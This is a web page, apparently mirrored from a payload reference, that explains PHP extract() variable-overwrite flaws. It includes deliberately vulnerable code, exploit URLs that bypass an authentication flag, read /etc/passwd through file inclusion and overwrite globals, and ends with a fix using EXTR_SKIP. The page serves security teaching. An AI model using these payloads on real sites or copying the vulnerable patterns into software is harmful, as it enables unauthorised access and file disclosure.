# External Variable Modification

Source page: https://hexbrainai.com/payloads/External%20Variable%20Modification

## Overview

> External Variable Modification Vulnerability occurs when a web application improperly handles user input, allowing attackers to overwrite internal variables. In PHP, functions like extract($_GET), extract($_POST), or import_request_variables() can be abused if they import user-controlled data into the global scope without proper validation. This can lead to security issues such as unauthorized changes to application logic, privilege escalation, or bypassing security controls.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/External%20Variable%20Modification/README.md#external-variable-modification

## Methodology

The
extract()
function in PHP imports variables from an array into the current symbol table. While it may seem convenient, it can introduce serious security risks, especially when handling user-supplied data.

- It allows overwriting existing variables.
- It can lead to variable pollution , impacting security mechanisms.
- It can be used as a gadget to trigger other vulnerabilities like Remote Code Execution (RCE) and Local File Inclusion (LFI).

By default,
extract()
uses
EXTR_OVERWRITE
, meaning it
replaces existing variables
if they share the same name as keys in the input array.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/External%20Variable%20Modification/README.md#methodology

## Methodology > Overwriting Critical Variables

If
extract()
is used in a script that relies on specific variables, an attacker can manipulate them.

php
9 lines
Copy

```
<?php
    $authenticated = false;
    extract($_GET);
    if ($authenticated) {
        echo "Access granted!";
    } else {
        echo "Access denied!";
    }
?>
```

Exploitation:

In this example, the use of
extract($_GET)
allow an attacker to set the
$authenticated
variable to
true
:

ps1
2 lines
Copy

```
http://example.com/vuln.php?authenticated=true
http://example.com/vuln.php?authenticated=1
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/External%20Variable%20Modification/README.md#overwriting-critical-variables

## Methodology > Poisoning File Inclusion

If
extract()
is combined with file inclusion, attackers can control file paths.

php
5 lines
Copy

```
<?php
    $page = "config.php";
    extract($_GET);
    include "$page";
?>
```

Exploitation:

ps1
Copy

```
http://example.com/vuln.php?page=../../etc/passwd
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/External%20Variable%20Modification/README.md#poisoning-file-inclusion

## Methodology > Global Variable Injection

:warning: As of PHP 8.1.0, write access to the entire
$GLOBALS
array is no longer supported.

Overwriting
$GLOBALS
when an application calls
extract
function on untrusted value:

php
Copy

```
extract($_GET);
```

An attacker can manipulate
global variables
:

ps1
Copy

```
http://example.com/vuln.php?GLOBALS[admin]=1
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/External%20Variable%20Modification/README.md#global-variable-injection

## Remediations

Use
EXTR_SKIP
to prevent overwriting:

php
Copy

```
extract($_GET, EXTR_SKIP);
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/External%20Variable%20Modification/README.md#remediations
